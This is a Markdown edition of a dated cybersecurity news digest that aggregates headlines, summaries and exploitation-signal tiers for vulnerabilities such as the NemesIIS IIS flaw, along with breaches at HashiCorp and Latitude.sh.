# SentryDigest

Clean Markdown twin of the current SentryDigest cybersecurity briefing.

- Canonical URL: https://sentrydigest.ricomanifesto.com/
- Issue Date: 2026-12-10
- Issue URL: https://sentrydigest.ricomanifesto.com/archive/2026-12-10/
- Last Updated: 2026-12-10T09:12:12.253Z
- Items: 45
- Machine Snapshot: https://sentrydigest.ricomanifesto.com/digest-bundle.json
- Prior Coverage (30d): https://sentrydigest.ricomanifesto.com/connections-30d.json
- Exploitation Signals (14d): https://sentrydigest.ricomanifesto.com/cve-signals.json
- CVE Discovery Leads: https://sentrydigest.ricomanifesto.com/cve-discovery-leads.json
- RSS Feed: https://sentrydigest.ricomanifesto.com/feed.xml
- LLM Context Index: https://sentrydigest.ricomanifesto.com/llms.txt

## Source Health Summary

- Configured sources: 20
- Enabled sources: 20
- Contributing sources: 12

- Krebs on Security: quiet (quiet for 1d, last contributed 2026-12-09T00:42:14.000Z)
- The Hacker News: active (11 items)
- Bleeping Computer: active (14 items)
- Dark Reading: active (4 items)
- CISA Cybersecurity Advisories: active (1 items)
- Google Project Zero: quiet (quiet for 17d, last contributed 2026-11-23T08:00:00.000Z)
- Microsoft Security: quiet (quiet for 1d, last contributed 2026-12-08T19:31:32.000Z)
- Cloudflare Security: active (1 items)
- Trail of Bits: quiet (quiet for 1d, last contributed 2026-12-08T12:00:00.000Z)
- SANS Internet Storm Center: active (2 items)
- SentinelOne Labs: quiet (quiet for 7d, last contributed 2026-12-02T14:00:03.000Z)
- Huntress: active (3 items)
- watchTowr Labs: stale (quiet for 34d, last contributed 2026-11-05T21:19:58.000Z)
- VulnCheck: quiet (quiet for 2d, last contributed 2026-12-08T00:00:00.000Z)
- SOCRadar: active (2 items)
- Rapid7: active (1 items)
- GreyNoise: quiet (quiet for 1d, last contributed 2026-12-09T00:00:00.000Z)
- Unit 42: active (2 items)
- Wiz Research: active (2 items)
- Field Effect: active (2 items)

## Cross-Report Context

- SentryInsight: mode `current`, report date `2026-12-09`, generated `2026-12-09T21:34:12Z`, checked `2026-12-10T09:11:57.135Z` ([https://sentryinsight.ricomanifesto.com/](https://sentryinsight.ricomanifesto.com/))
- GRCInsight: mode `current`, report date `2026-12-10`, generated `2026-12-10T00:47:54.715562Z`, checked `2026-12-10T09:11:57.969Z` ([https://grcinsight.ricomanifesto.com/](https://grcinsight.ricomanifesto.com/))
- SentrySearch: search and verification workspace ([https://sentrysearch.ricomanifesto.com/](https://sentrysearch.ricomanifesto.com/))
- Security & GRC Notes: email briefings combining active exploitation, governance shifts, and security radar ([https://newsletter.ricomanifesto.com/](https://newsletter.ricomanifesto.com/))

## Active Exploitation Signals

Signals fuse deterministic public catalogs (CISA KEV, ENISA EUVD, FIRST EPSS) with multi-source reporting velocity across the 14-day digest window. Tiers prioritize defender review and do not assert unverified compromise.

- **CVE-2026-142748** (Going Wild (Mass Exploitation)): 11 publishers (7d) | 11 in 24h | MDR: CISA Cybersecurity Advisories, GreyNoise, Huntress, Rapid7, SOCRadar, Unit 42 | CISA KEV | ENISA EUVD Exploited | EPSS 95.5% | CVSS 9.8 Pre-Auth | Active exploitation reported | PoC / Weaponization | Supporting items: [Dark Reading: Critical Microsoft 'NemesIIS' Flaw Under Active Exploitation](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-a7de4049d7db); [Unit 42: NemesIIS: Critical Unauthenticated Vulnerability in Microsoft IIS ASP.NET Actively Exploited](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-2e140b33a217); [Huntress: Exploitation of NemesIIS (CVE-2026-142748) Targets IIS Servers Running ASP.NET](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-43711e9b8a94); [Field Effect: Mass exploitation of NemesIIS (CVE-2026-142748) against IIS servers](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-84d3dd553416); [CISA Cybersecurity Advisories: CISA Adds Six Known Exploited Vulnerabilities to Catalog](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-c7da010ead1f)
  - Discovery leads (unverified): [msrc.microsoft.com: published](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-142748) (vendor_advisory_or_waf); [support.microsoft.com: KB5134786](https://support.microsoft.com/help/5134786) (vendor_advisory_or_waf); [support.microsoft.com: KB5137282](https://support.microsoft.com/help/5137282) (vendor_advisory_or_waf); [support.microsoft.com: KB5137284](https://support.microsoft.com/help/5137284) (vendor_advisory_or_waf); [support.microsoft.com: KB5137287](https://support.microsoft.com/help/5137287) (vendor_advisory_or_waf); [support.microsoft.com: KB5137289](https://support.microsoft.com/help/5137289) (vendor_advisory_or_waf); [support.microsoft.com: KB5137290](https://support.microsoft.com/help/5137290) (vendor_advisory_or_waf); [support.microsoft.com: KB5137295](https://support.microsoft.com/help/5137295) (vendor_advisory_or_waf)
- **CVE-2026-144435** (Confirmed Active Exploitation): 2 publishers (7d) | 2 in 24h | MDR: CISA Cybersecurity Advisories | CISA KEV | ENISA EUVD Exploited | CVSS 8.5 | Active exploitation reported | Supporting items: [The Hacker News: F5 Warns of Two Actively Exploited Flaws, Including Critical BIG-IP RCE Vulnerability](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-dfc768aefd1c); [CISA Cybersecurity Advisories: CISA Adds Six Known Exploited Vulnerabilities to Catalog](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-c7da010ead1f)
  - Discovery leads (unverified): [cisasurvey.gov1.qualtrics.com: KEV Nomination Form](https://cisasurvey.gov1.qualtrics.com/jfe/form/SV_1Zwu52kgK2OYf3w) (primary_research_lead)
- **CVE-2026-131530** (Confirmed Active Exploitation): 2 publishers (7d) | 2 in 24h | MDR: CISA Cybersecurity Advisories | CISA KEV | ENISA EUVD Exploited | CVSS 6.5 Pre-Auth | Active exploitation reported | Supporting items: [The Hacker News: Hackers Exploit Cisco Secure Email Gateway Flaw That Can Grant Full Root Access](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-35c3cef3576b); [CISA Cybersecurity Advisories: CISA Adds Six Known Exploited Vulnerabilities to Catalog](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-c7da010ead1f)
  - Discovery leads (unverified): [cisasurvey.gov1.qualtrics.com: KEV Nomination Form](https://cisasurvey.gov1.qualtrics.com/jfe/form/SV_1Zwu52kgK2OYf3w) (primary_research_lead)
- **CVE-2026-23871** (Confirmed Active Exploitation): 1 publisher (7d) | MDR: CISA Cybersecurity Advisories | CISA KEV | ENISA EUVD Exploited | EPSS 43.1% | CVSS 3.5 | Active exploitation reported | Supporting items: [CISA Cybersecurity Advisories: CISA Adds Six Known Exploited Vulnerabilities to Catalog](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-c7da010ead1f)
  - Discovery leads (unverified): [cisasurvey.gov1.qualtrics.com: KEV Nomination Form](https://cisasurvey.gov1.qualtrics.com/jfe/form/SV_1Zwu52kgK2OYf3w) (primary_research_lead)
- **CVE-2026-52910** (Confirmed Active Exploitation): 1 publisher (7d) | MDR: CISA Cybersecurity Advisories | CISA KEV | ENISA EUVD Exploited | EPSS 5.0% | CVSS 7.8 | Active exploitation reported | Supporting items: [CISA Cybersecurity Advisories: CISA Adds Six Known Exploited Vulnerabilities to Catalog](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-c7da010ead1f)
  - Discovery leads (unverified): [cisasurvey.gov1.qualtrics.com: KEV Nomination Form](https://cisasurvey.gov1.qualtrics.com/jfe/form/SV_1Zwu52kgK2OYf3w) (primary_research_lead)
- **CVE-2026-145717** (Confirmed Active Exploitation): 1 publisher (7d) | MDR: CISA Cybersecurity Advisories | CISA KEV | ENISA EUVD Exploited | CVSS 9.3 Pre-Auth | Active exploitation reported | Supporting items: [CISA Cybersecurity Advisories: CISA Adds Six Known Exploited Vulnerabilities to Catalog](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-c7da010ead1f)
  - Discovery leads (unverified): [cisasurvey.gov1.qualtrics.com: KEV Nomination Form](https://cisasurvey.gov1.qualtrics.com/jfe/form/SV_1Zwu52kgK2OYf3w) (primary_research_lead)

## Briefing Items

### 1. [Microsoft confirms Bluetooth issues after December Windows updates](https://www.bleepingcomputer.com/news/microsoft/microsoft-confirms-bluetooth-calling-issues-after-december-updates/)

- Source: Bleeping Computer | Published: 2026-12-10T08:40:20.000Z | Severity: Monitor | Anchor: [#reporting-60e890dcc80c](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-60e890dcc80c)
- Summary: Microsoft has confirmed that this month's Windows 11 KB5135566 security update is causing Bluetooth issues that prevent users from making calls using hands-free devices…
- Earlier related coverage (30d): [Microsoft testing fix for Windows 11 Bluetooth audio quality drops](https://sentrydigest.ricomanifesto.com/archive/2026-11-23/#reporting-fb4c07fac3ca) (17d earlier, 2026-11-23, related: Bluetooth)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 2. [Texas, Maryland confirm cyber incidents as unemployment sites go dark](https://www.bleepingcomputer.com/news/security/texas-maryland-confirm-cyber-incidents-as-unemployment-sites-go-dark/)

- Source: Bleeping Computer | Published: 2026-12-10T08:01:11.000Z | Severity: Monitor | Anchor: [#reporting-f956fb7669a3](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-f956fb7669a3)
- Summary: The Texas Workforce Commission (TWC) has confirmed a cyber incident behind its days-long unemployment portal outage, following reports of hijacked claimant accounts. The U.S. Labor Department has opened a criminal probe as attacks hit unemployment systems in at least 17 states…
- Earlier related coverage (30d): [Texas Workforce Commission down for days amid account hijack reports](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-7c15fd53a01f) (2d earlier, 2026-12-09, related: TWC, Texas, Workforce)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 3. [Critical NemesIIS Microsoft flaw now widely exploited in attacks](https://www.bleepingcomputer.com/news/security/critical-nemesiis-microsoft-flaw-now-widely-exploited-in-attacks/)

- Source: Bleeping Computer | Published: 2026-12-10T07:35:31.000Z | Severity: Elevated | Anchor: [#reporting-8e409a758871](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-8e409a758871) | Categories: Exploitation, Vulnerability
- Summary: Threat actors have begun exploiting a critical ASP.NET vulnerability (dubbed NemesIIS) in widespread attacks hours after Microsoft released security patches on Tuesday…
- Earlier related coverage (30d): [Microsoft Patches Critical ASP.NET Flaw (9.8) Enabling Unauthenticated RCE via One HTTP Request](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-26a85b116311) (1d earlier, 2026-12-09, related: ASP.NET, NemesIIS); [ThreatWatch: NemesIIS (CVE-2026-142748) Tracker](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-68f383916161) (1d earlier, 2026-12-09, related: NemesIIS)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 4. [Apache Patches Critical HTTP/2 Flaw That Could Allow RCE on Servers Using Reverse DNS Lookups](https://thehackernews.com/2026/12/apache-patches-critical-http2-flaw-that.html)

- Source: The Hacker News | Published: 2026-12-10T07:27:01.000Z | Severity: Elevated | Anchor: [#reporting-162952dfcef9](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-162952dfcef9) | Categories: Vulnerability
- Summary: A critical flaw in Apache HTTP Server's HTTP/2 module allows a remote attacker to corrupt the server's memory, crash one of its child processes, and potentially lead to remote code execution. Only servers that have HTTP/2 turned on and that perform reverse DNS lookups of a client's address are affected. Version 2.4.72, released yesterday, fixes the flaw. The Apache Software Foundation…
- Earlier related coverage (30d): [Critical Apache Roller RCE Flaw Under Active Exploitation, No Authentication Required](https://sentrydigest.ricomanifesto.com/archive/2026-11-18/#reporting-6ec0dce548ff) (22d earlier, 2026-11-18, related: Apache, Foundation); [Critical Apache HTTP/2 Flaw Could Let Unauthenticated Attackers Execute Code Remotely](https://sentrydigest.ricomanifesto.com/archive/2026-11-12/#reporting-b92486adb822) (28d earlier, 2026-11-12, related: Apache); [Apache HTTP Server patches critical HTTP/2 remote code execution flaw](https://sentrydigest.ricomanifesto.com/archive/2026-11-12/#reporting-e1501a330e51) (28d earlier, 2026-11-12, related: Apache)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 5. [Attackers Target Ivanti ITSM Just One Day After Patch Released for CVSS 10.0 RCE Flaw](https://thehackernews.com/2026/12/attackers-target-ivanti-itsm-just-one.html)

- Source: The Hacker News | Published: 2026-12-10T06:41:22.000Z | Severity: Elevated | Anchor: [#reporting-37d2927d0d82](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-37d2927d0d82) | Categories: Exploitation, Vulnerability
- Summary: Threat actors have been observed attempting to break into Ivanti IT Service Management (ITSM) and execute arbitrary code, according to telemetry data from Previdian. The threat intelligence firm said it observed an exploitation attempt targeting Ivanti ITSM through its global honeypot network. The activity took the form of a crafted HTTP POST request containing a JSON-based .NET…
- Earlier related coverage (30d): [Ivanti, SAP, and WatchGuard Patch Critical Flaws, Including Three CVSS 10.0 Bugs Requiring No Login](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-336e0ce7e8e4) (1d earlier, 2026-12-09, related: ITSM, Ivanti)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 6. [F5 Warns of Two Actively Exploited Flaws, Including Critical BIG-IP RCE Vulnerability](https://thehackernews.com/2026/12/f5-warns-of-two-actively-exploited.html)

- Source: The Hacker News | Published: 2026-12-10T06:25:53.000Z | Severity: Critical | Anchor: [#reporting-dfc768aefd1c](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-dfc768aefd1c) | Categories: AI Security, Exploitation, Vulnerability | CVEs: CVE-2026-144435
- Summary: Two security vulnerabilities impacting F5 BIG-IP Access Policy Manager (APM), AI Guardrails, and AI Red Team have come under active exploitation, F5 said Wednesday. The first of the two flaws is CVE-2026-144435 (CVSS v3 score: 6.5/CVSS v4 score: 8.5), which affects the Web Interface of F5 AI Guardrails and F5 AI Red Team. "When the CAI_MODERATOR_ALLOW_WORKFLOW_PRIVATE_URL configuration is set…
- Earlier related coverage (30d): [F5 Warns 6 Critical BIG-IP Flaws Can Crash Traffic in Specific Setups, May Allow RCE](https://sentrydigest.ricomanifesto.com/archive/2026-11-18/#reporting-4ab4f5e03685) (22d earlier, 2026-11-18, related: APM, BIG-IP, F5); [F5 releases emergency patches for critical BIG-IP RCE flaws](https://sentrydigest.ricomanifesto.com/archive/2026-11-20/#reporting-6008bba5a127) (20d earlier, 2026-11-20, related: BIG-IP, F5)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 7. [Hackers Exploit Cisco Secure Email Gateway Flaw That Can Grant Full Root Access](https://thehackernews.com/2026/12/hackers-exploit-cisco-secure-email.html)

- Source: The Hacker News | Published: 2026-12-10T06:20:08.000Z | Severity: Critical | Anchor: [#reporting-35c3cef3576b](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-35c3cef3576b) | Categories: Exploitation, Vulnerability | CVEs: CVE-2026-131530
- Summary: Cisco has released security updates for a Critical-severity security flaw impacting Secure Email Gateway that has come under active exploitation in the wild. The vulnerability, tracked as CVE-2026-131530 (CVSS score: 6.5), is a case of code injection impacting the Anti-Spam engine of Cisco AsyncOS Software for Cisco Secure Email Gateway that could allow an unauthenticated, remote attacker to…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 8. [HashiCorp confirms Terraform cloud breach, suspends services](https://www.bleepingcomputer.com/news/security/hashicorp-confirms-terraform-cloud-breach-suspends-services/)

- Source: Bleeping Computer | Published: 2026-12-09T23:05:10.000Z | Severity: Critical | Anchor: [#reporting-3fc67faed671](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-3fc67faed671) | Categories: Cloud, Data Breach
- Summary: IBM subsidiary HashiCorp has suspended its HCP Terraform cloud services after discovering that attackers gained unauthorized access to the environment, as the company continues to investigate a security breach disclosed earlier this week…
- Earlier related coverage (30d): [HashiCorp GitHub breach exposes keys used to publish software](https://sentrydigest.ricomanifesto.com/archive/2026-12-08/#reporting-25b12c711f53) (2d earlier, 2026-12-08, related: HashiCorp, Terraform); [HashiCorp Urges Users to Pause Automated Terraform and Vault Upgrades After CI Attack](https://sentrydigest.ricomanifesto.com/archive/2026-12-08/#reporting-70d03caf778b) (1d earlier, 2026-12-08, related: HashiCorp, Terraform)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [GRCInsight (cited in current report)](https://grcinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 9. [Critical Microsoft 'NemesIIS' Flaw Under Active Exploitation](https://www.darkreading.com/vulnerabilities-threats/critical-microsoft-nemesiis-flaw-active-exploitation)

- Source: Dark Reading | Published: 2026-12-09T22:52:05.000Z | Severity: Critical | Anchor: [#reporting-a7de4049d7db](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-a7de4049d7db) | Categories: Exploitation, Vulnerability | CVEs: CVE-2026-142748
- Summary: CVE-2026-142748, a remote code execution flaw affecting Microsoft's Internet Information Services (IIS), could have a broad reach across the tech ecosystem.
- Handoffs: [SentryInsight (CVE analysis: CVE-2026-142748)](https://sentryinsight.ricomanifesto.com/#cve-2026-142748), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 10. [NemesIIS: Critical Unauthenticated Vulnerability in Microsoft IIS ASP.NET Actively Exploited](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/)

- Source: Unit 42 | Published: 2026-12-09T22:30:29.000Z | Severity: Critical | Anchor: [#reporting-2e140b33a217](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-2e140b33a217) | Categories: Exploitation, Vulnerability | CVEs: CVE-2026-142748
- Summary: Analysis of CVE-2026-142748 (NemesIIS), a critical unauthenticated RCE flaw in Microsoft IIS .NET Framework. Read the analysis and patching guidance. The post NemesIIS: Critical Unauthenticated Vulnerability in Microsoft IIS ASP.NET Actively Exploited appeared first on Unit 42.
- Earlier related coverage (30d): [Microsoft Closes 2026 With 1,300+ Patch Tuesday Fixes](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-466f8486f418) (1d earlier, 2026-12-09, related: NET, NemesIIS); [Hackers Exploit Critical ASP.NET Anti-CSRF Library Flaw Allowing Unauthenticated RCE](https://sentrydigest.ricomanifesto.com/archive/2026-11-23/#reporting-659149ed49d8) (16d earlier, 2026-11-23, related: ASP.NET)
- Handoffs: [SentryInsight (CVE analysis: CVE-2026-142748)](https://sentryinsight.ricomanifesto.com/#cve-2026-142748), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 11. [Fortra Confirms Cobalt Strike Disruption Was a Cyberattack](https://www.darkreading.com/cyberattacks-data-breaches/fortra-confirms-cobalt-strike-disruption-cyberattack)

- Source: Dark Reading | Published: 2026-12-09T21:14:07.000Z | Severity: Monitor | Anchor: [#reporting-ea8321b9a202](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-ea8321b9a202) | Categories: AI Security
- Summary: The company said an unspecified incident where it revoked all Cobalt Strike licenses and took its download server offline was a cyberattack with an AI-assisted component.
- Earlier related coverage (30d): [Fortra revokes all Cobalt Strike license keys after cyberattack](https://sentrydigest.ricomanifesto.com/archive/2026-12-08/#reporting-b53db712d0de) (1d earlier, 2026-12-08, related: Cobalt, Strike); [Fortra Revokes All Current Cobalt Strike License Keys After Reported AI-Driven Cyberattack](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-d49cc446e1bf) (1d earlier, 2026-12-09, related: Cobalt, Strike)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 12. [TeamViewer patches critical remote code execution vulnerability chain](https://fieldeffect.com/blog/teamviewer-critical-rce-vulnerability-chain)

- Source: Field Effect | Published: 2026-12-09T21:09:29.000Z | Severity: Critical | Anchor: [#reporting-2b84208d23f5](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-2b84208d23f5) | Categories: Cloud, Exploitation, Vulnerability | CVEs: CVE-2026-125690
- Summary: At a glance: TeamViewer disclosed and patched CVE-2026-125690 on December 7, 2026, a critical vulnerability chain that lets an unauthenticated threat actor execute code on devices running vulnerable TeamViewer Remote, Tensor, or ONE clients, with no user interaction. Successful exploitation can allow unauthenticated remote code execution over a network without user interaction. TeamViewer devices are reached through TeamViewer's cloud by ID, not through an inbound firewall port, so blocking inbound traffic does not reduce exposure. Upgrading the client removes the vulnerability. Removing the client, stopping its service, or blocking its outbound connections to TeamViewer's servers removes the device from reach.
- Earlier related coverage (30d): [TeamViewer Warns of Critical CVSS 10.0 Flaw That Could Allow Remote Code Execution](https://sentrydigest.ricomanifesto.com/archive/2026-12-07/#reporting-38986ea40c4c) (2d earlier, 2026-12-07, same CVE: CVE-2026-125690); [TeamViewer urges customers to patch max severity RCE chain](https://sentrydigest.ricomanifesto.com/archive/2026-12-07/#reporting-7902961a7a9a) (2d earlier, 2026-12-07, related: TeamViewer)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [GRCInsight (cited in current report)](https://grcinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 13. [Exploitation of NemesIIS (CVE-2026-142748) Targets IIS Servers Running ASP.NET](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet)

- Source: Huntress | Published: 2026-12-09T21:00:00.000Z | Severity: Elevated | Anchor: [#reporting-43711e9b8a94](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-43711e9b8a94) | Categories: Exploitation, Vulnerability | CVEs: CVE-2026-142748
- Summary: Huntress is seeing exploitation of NemesIIS (CVE-2026-142748) on IIS servers. Here is what we observed, how to hunt for it, and what to patch.
- Handoffs: [SentryInsight (CVE analysis: CVE-2026-142748)](https://sentryinsight.ricomanifesto.com/#cve-2026-142748), [GRCInsight (cited in current report)](https://grcinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 14. [Bare metal host Latitude.sh breach led to customer server hacks](https://www.bleepingcomputer.com/news/security/bare-metal-host-latitudesh-breach-led-to-customer-server-hacks/)

- Source: Bleeping Computer | Published: 2026-12-09T20:57:15.000Z | Severity: Critical | Anchor: [#reporting-e796232c43d6](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-e796232c43d6) | Categories: Cloud, Data Breach
- Summary: Cloud infrastructure provider Latitude.sh was hit by a cyberattack that caused service disruption to the management platform and virtual machines…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [GRCInsight (cited in current report)](https://grcinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 15. [Open-sourcing the new security-audit skill: Built from the bugs we found and the ones we missed](https://blog.cloudflare.com/new-security-audit-skill/)

- Source: Cloudflare Security | Published: 2026-12-09T20:27:24.000Z | Severity: Monitor | Anchor: [#reporting-a09bb12f9ff0](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-a09bb12f9ff0) | Categories: AI Security, Compliance
- Summary: Our open source security-audit skill has a new version. It finds bugs that other open source tools miss, runs on any modern frontier model, and is built from everything we’ve learned finding bugs at scale.
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [GRCInsight (general report)](https://grcinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 16. [ClickFix attacks install OpenCode AI agent to steal victim’s data](https://www.bleepingcomputer.com/news/security/clickfix-attacks-install-opencode-ai-agent-to-steal-victims-data/)

- Source: Bleeping Computer | Published: 2026-12-09T20:11:08.000Z | Severity: Monitor | Anchor: [#reporting-671702f3fca8](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-671702f3fca8) | Categories: AI Security
- Summary: A ClickFix campaign targeting cryptocurrency users abuses the legitimate OpenCode app to deliver malicious instructions to AI agents through scripts installed on compromised Windows systems…
- Earlier related coverage (30d): [ClickFix campaign targets crypto users with AI coding agent](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-cc4ac10108b5) (1d earlier, 2026-12-09, related: ClickFix); [How Attackers Are Adapting ClickFix Into Longer Attack Chains](https://sentrydigest.ricomanifesto.com/archive/2026-12-03/#reporting-456662bd5057) (6d earlier, 2026-12-03, related: ClickFix); [ROMULUS ClickFix Attacks Deliver RAT That Can Spy on Users and Control PCs](https://sentrydigest.ricomanifesto.com/archive/2026-11-20/#reporting-e40617893cab) (19d earlier, 2026-11-20, related: ClickFix)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 17. [CMMC Change Control: Block Attacks Without Delay | Huntress](https://www.huntress.com/blog/cmmc-change-control)

- Source: Huntress | Published: 2026-12-09T19:30:00.000Z | Severity: Monitor | Anchor: [#reporting-4efbbdf1d434](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-4efbbdf1d434)
- Summary: CMMC change control requires approval for system changes. Learn how pre-approving security-improving changes lets you block attackers faster.
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 18. [NemesIIS - patch your Microsoft IIS servers immediately, (Wed, Dec 9th)](https://isc.sans.edu/diary/rss/33592)

- Source: SANS Internet Storm Center | Published: 2026-12-09T18:20:17.000Z | Severity: Elevated | Anchor: [#reporting-73fb1886a0be](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-73fb1886a0be) | Categories: Exploitation, Vulnerability
- Summary: EDIT: since the full RCE exploit is out, and this can be easily made wormable, we are raising Infocon to YELLOW.
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 19. [Threat Hunting With Cloudflare's GraphQL Analytics API, (Wed, Dec 9th)](https://isc.sans.edu/diary/rss/33594)

- Source: SANS Internet Storm Center | Published: 2026-12-09T18:12:08.000Z | Severity: Monitor | Anchor: [#reporting-f012440ab613](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-f012440ab613)
- Summary: How can you know if you are being targeted with attacks like NemesIIS if you have a CloudFlare Web Application Firewall (WAF)? Everything in this diary assumes one thing about your setup. Your site sits behind a WAF, and the origin server only accepts requests that come through it. By origin, I mean the server that actually hosts the site. Anything that tries to reach the origin on its own IP address, on another port or by any other route around the WAF gets no answer. If that is not the case yet, the GraphQL datasets will be missing whatever an attacker chooses to send directly. The techniques below lose most of their value in that situation, so it is worth closing that gap first. The What to Do section near the end explains how to close it and how to check it from the outside.
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 20. [How Agentic AI Is Changing the Healthcare Cyberthreat Landscape](https://unit42.paloaltonetworks.com/agentic-ai-healthcare-landscape/)

- Source: Unit 42 | Published: 2026-12-09T17:40:58.000Z | Severity: Monitor | Anchor: [#reporting-bf5e23c06e1b](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-bf5e23c06e1b) | Categories: AI Security
- Summary: Adversaries use agentic AI to target healthcare at machine speed. Learn how to defend clinical AI, protect patient data and close the defensive window. The post How Agentic AI Is Changing the Healthcare Cyberthreat Landscape appeared first on Unit 42.
- Earlier related coverage (30d): [One Does Not Simply Panic About Agentic AI, (Mon, Dec 7th)](https://sentrydigest.ricomanifesto.com/archive/2026-12-08/#reporting-5f020e52b9db) (2d earlier, 2026-12-08, related: Agentic)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 21. [Russia-Linked Caspian Raven Hackers Target 36 Entities in Cyber Espionage Campaign](https://thehackernews.com/2026/12/russia-linked-caspian-raven-hackers.html)

- Source: The Hacker News | Published: 2026-12-09T17:28:54.000Z | Severity: Monitor | Anchor: [#reporting-be42a82a217a](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-be42a82a217a)
- Summary: Cybersecurity researchers have disclosed details of a cyber espionage campaign targeting energy, defense, government, and aviation organizations across Central Asia and the Caucasus. The activity, tracked by Check Point Research (CPR) under the moniker Caspian Raven, is assessed to be a Russian state-aligned operation targeting Kazakhstan, Uzbekistan, Armenia, Azerbaijan, Georgia, and Türkiye.
- Earlier related coverage (30d): [Hackers Compromise 24 Check Point Management Servers in Suspected AI-Driven Attack Campaign](https://sentrydigest.ricomanifesto.com/archive/2026-11-25/#reporting-d5f3ce6a4d9a) (14d earlier, 2026-11-25, related: Check, Point); [Hackers compromise Check Point Servers in 22 organizations](https://sentrydigest.ricomanifesto.com/archive/2026-11-24/#reporting-53f2a1acf596) (15d earlier, 2026-11-24, related: Check, Point); [Hackers Exploit PHP2Shell Flaws in Check Point Gateways to Deploy TSGA Backdoor and Wipe ESXi Files](https://sentrydigest.ricomanifesto.com/archive/2026-11-13/#reporting-69d1a63879fd) (26d earlier, 2026-11-13, related: Check, Point)
